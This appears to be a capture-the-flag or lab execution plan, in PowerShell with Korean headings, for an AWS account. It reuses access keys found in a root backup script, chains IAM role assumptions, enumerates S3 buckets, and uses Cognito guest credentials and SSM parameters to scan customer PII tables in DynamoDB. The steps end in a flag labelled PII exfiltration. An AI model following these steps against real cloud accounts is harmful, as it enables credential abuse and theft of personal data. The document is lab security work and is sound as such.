# AWS & PII Execution Plan (Account 788365607228)

## 실행 환경
- **OS**: Windows (PowerShell 7+)
- **기준일**: 2026-08-20
- **AWS 계정**: 788365607228
- **AWS 리전**: ap-northeast-2
- **사전조건**: Stage 3 root 권한 확보

---

# AWS (Identity & Storage)

## A-01: 기본 신원 확인 (STS GetCallerIdentity)

### 명령
```powershell
# Stage 3 root에서 /root/backup-to-cloud.sh 로드
# AWS 자격증명 환경변수 추출 (값은 private 파일에만)
python (Join-Path $PRIVATE "stage3_aws_identity_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "A-01"
    description = "Initial AWS identity - STS GetCallerIdentity"
    source = "root backup script"
    aws_user_arn = "arn:aws:iam::788365607228:user/secu-wave-user"
    account_id = 788365607228
    caller_type = "IAMUser"
    sts_calls = 1
    credential_exposure = "Access Key and Secret from backup script"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "A-01_aws_base_identity.json")
```

---

## A-02: Role 체이닝 (assume role)

### 명령
```powershell
# 1단계: secu-wave-user로 Role-SW-Dev 가정
# 2단계: Role-SW-Dev로 Role-SW-DataAccess 가정
# 각 900초 세션
python (Join-Path $PRIVATE "stage3_aws_chained_s3_read_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "A-02"
    description = "AWS role chaining - secu-wave-user → Role-SW-Dev → Role-SW-DataAccess"
    initial_user = "secu-wave-user"
    role_1 = "Role-SW-Dev"
    role_1_session_duration = 900
    role_2 = "Role-SW-DataAccess"
    role_2_session_duration = 900
    final_principal = "assumed-role/Role-SW-DataAccess/..."
    s3_access_acquired = $true
    account_id_verified = 788365607228
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "A-02_aws_role_chain.json")
```

---

## A-03: S3 버킷 열거 및 오브젝트 읽기

### 명령
```powershell
# 3개 버킷 스캔 (100개 이내)
# 각 오브젝트 64 KiB 상한

# Bucket 1: secuwave-backup-artifacts
aws s3 ls s3://secuwave-backup-artifacts/ --profile role-sw-dataaccess
aws s3 cp s3://secuwave-backup-artifacts/cognito-pool-config.json . --profile role-sw-dataaccess

# Bucket 2: secuwave-snakegallery-pjt
aws s3 ls s3://secuwave-snakegallery-pjt/ --profile role-sw-dataaccess

# Bucket 3: secuwave-infra-sys
aws s3 ls s3://secuwave-infra-sys/ --profile role-sw-dataaccess
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "A-03"
    description = "S3 bucket enumeration with limited object read"
    buckets_found = @(
        "secuwave-backup-artifacts",
        "secuwave-snakegallery-pjt",
        "secuwave-infra-sys"
    )
    cognito_discovery = @{
        user_pool_id = "ap-northeast-2_P8Ocdd0Zr"
        identity_pool_id = "ap-northeast-2:befd020a-6c68-45ac-91e2-9aea9139d857"
        region = "ap-northeast-2"
    }
    crm_api_found = $true
    customer_table_found = "secuwave-customers"
    objects_read_limit = "64 KiB"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "A-03_aws_s3_buckets.json")
```

---

## A-04: 백업 프로필 & IAM 활성 키 상관관계

### 명령
```powershell
# 백업 credential material 분석
python (Join-Path $PRIVATE "stage3_aws_backup_credentials_material_once.py")

# IAM 활성 키 메타데이터 조회
python (Join-Path $PRIVATE "stage3_aws_protected_user_access_key_correlation_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "A-04"
    description = "Backup profile IAM key correlation"
    backup_profiles_found = @("backup-admin", "secu-wave-mentor")
    backup_admin_access_key_match = $true
    backup_admin_correlation = "secu-wave-conf"
    secu_wave_mentor_correlation = "mismatch"
    underlying_iam_user = "secu-wave-conf"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "A-04_aws_backup_admin_correlation.json")
```

---

## A-05: backup-admin 신원 최종 확인

### 명령
```powershell
# backup-admin 프로필로 STS GetCallerIdentity
python (Join-Path $PRIVATE "stage3_backup_admin_sts_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "A-05"
    description = "backup-admin final identity gate - STS verification"
    profile = "backup-admin"
    account_id = 788365607228
    iam_user_arn = "arn:aws:iam::788365607228:user/secu-wave-conf"
    caller_type = "IAMUser"
    identity_verified = $true
    next_step = "PII verification via Cognito and DynamoDB"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "A-05_aws_backup_admin_identity.json")
```

---

# PII (DynamoDB & Cognito)

## PII-01: Cognito 게스트 자격으로 customers 샘플 조회

### 명령
```powershell
# Cognito Identity Pool GetId
# Cognito Identity Pool GetCredentialsForIdentity
# DynamoDB Scan with Limit=20

python (Join-Path $PRIVATE "stage3_cognito_guest_dynamodb_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "PII-01"
    description = "Cognito unauthenticated guest access to customers table (sample 20)"
    identity_pool = "ap-northeast-2:befd020a-6c68-45ac-91e2-9aea9139d857"
    cognito_requests = 3
    requests_status = @(200, 200, 200)
    table_scanned = "secuwave-customers"
    sample_size = 20
    last_evaluated_key_present = $true
    pagination_attempted = "forbidden"
    pii_fields_found = @(
        "name",
        "email",
        "phone",
        "address",
        "bizname",
        "biznum",
        "registration_date",
        "last_login",
        "password_hash"
    )
    request_id = "KFEVN1D82ML64Q3GI700GOO0SNVV4KQNSO5AEMVJF66Q9ASUAAJG"
    response_sha256 = "7db35fec7c1fd37869567f01f3f5b8f7998cbaeb43356186a476adf7e76e6ebd"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "PII-01_cognito_customers.json")
```

---

## PII-02: SSM Parameter Store - 테이블명 확인

### 명령
```powershell
# /prod/dynamodb/access-note 조회
# /prod/dynamodb/table-name 조회

python (Join-Path $PRIVATE "stage3_backup_admin_exact_ssm_once.py")
python (Join-Path $PRIVATE "stage3_backup_admin_table_name_ssm_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "PII-02"
    description = "SSM Parameter Store - exact table name resolution"
    parameters_read = 2
    parameters = @(
        @{
            name = "/prod/dynamodb/access-note"
            value = "Member data access by secu-wave-conf"
            request_id = "Not collected"
        },
        @{
            name = "/prod/dynamodb/table-name"
            value = "secuwave-members"
            request_id = "Not collected"
        }
    )
    correct_table_name = "secuwave-members"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "PII-02_ssm_parameters.json")
```

---

## PII-03: secuwave-members DescribeTable & 샘플 조회

### 명령
```powershell
# DescribeTable (테이블 메타데이터)
# Scan with Limit=20 (샘플)

python (Join-Path $PRIVATE "stage3_backup_admin_members_sample_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "PII-03"
    description = "secuwave-members table metadata and sample scan"
    table_name = "secuwave-members"
    table_status = "ACTIVE"
    item_count = 1001
    key_schema = @{
        hash_key = "id"
        hash_key_type = "S"
    }
    fields_confirmed = @(
        "id",
        "name",
        "email",
        "phone",
        "address",
        "registration_date",
        "last_login",
        "password_hash"
    )
    sample_size = 20
    request_id = "MRDB53PSP1ISUJCJ3E282E4A67VV4KQNSO5AEMVJF66Q9ASUAAJG"
    response_sha256 = "0d55f107e194af195751670d63a93518d7d2f3817787ba70052028fc2d237150"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "PII-03_members_metadata.json")
```

---

## PII-04: ID-only 전체 스캔 (1,001개)

### 명령
```powershell
# Scan with ProjectionExpression=id only
# LastEvaluatedKey 확인

python (Join-Path $PRIVATE "stage3_backup_admin_members_ids_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "PII-04"
    description = "Complete ID-only scan of members table"
    total_items = 1001
    scanned_count = 1001
    last_evaluated_key = $null
    pagination_complete = $true
    normal_id_pattern = "UDDDD"
    normal_ids_count = 1000
    anomalous_id = "SSM-FLAG"
    anomalous_ids_count = 1
    projection = "id only"
    request_id = "I1S05SU1MFSUK031MD09QBCOERVV4KQNSO5AEMVJF66Q9ASUAAJG"
    response_sha256 = "b0058da1b7252f4cbab06f11372d92ea50a8744aca927c88b6eb8d7b56fb0a85"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "PII-04_members_ids_scan.json")
```

---

## PII-05: FLAG GetItem (최종)

### 명령
```powershell
# GetItem with id=SSM-FLAG

python (Join-Path $PRIVATE "stage3_backup_admin_members_flag_item_once.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "PII-05"
    description = "Final flag extraction - GetItem from secuwave-members"
    table = "secuwave-members"
    key_id = "SSM-FLAG"
    flag = "FLAG{ssm_plaintext_to_pii_exfiltration}"
    vulnerability_chain = "SSM plaintext storage → overpermissioned IAM role → direct DynamoDB access"
    consequence = "PII exfiltration"
    response_sha256 = "ac014e4100fefc7bd0f961bc853286fc57d424a56bda6f2e48c3dc0fd80f1080"
    raw_item = "private - not disclosed"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "PII-05_flag_item.json")
```

---

## 최종 증적 체크리스트 (AWS & PII)

- [ ] A-01_aws_base_identity.json
- [ ] A-02_aws_role_chain.json
- [ ] A-03_aws_s3_buckets.json
- [ ] A-04_aws_backup_admin_correlation.json
- [ ] A-05_aws_backup_admin_identity.json
- [ ] PII-01_cognito_customers.json
- [ ] PII-02_ssm_parameters.json
- [ ] PII-03_members_metadata.json
- [ ] PII-04_members_ids_scan.json
- [ ] PII-05_flag_item.json
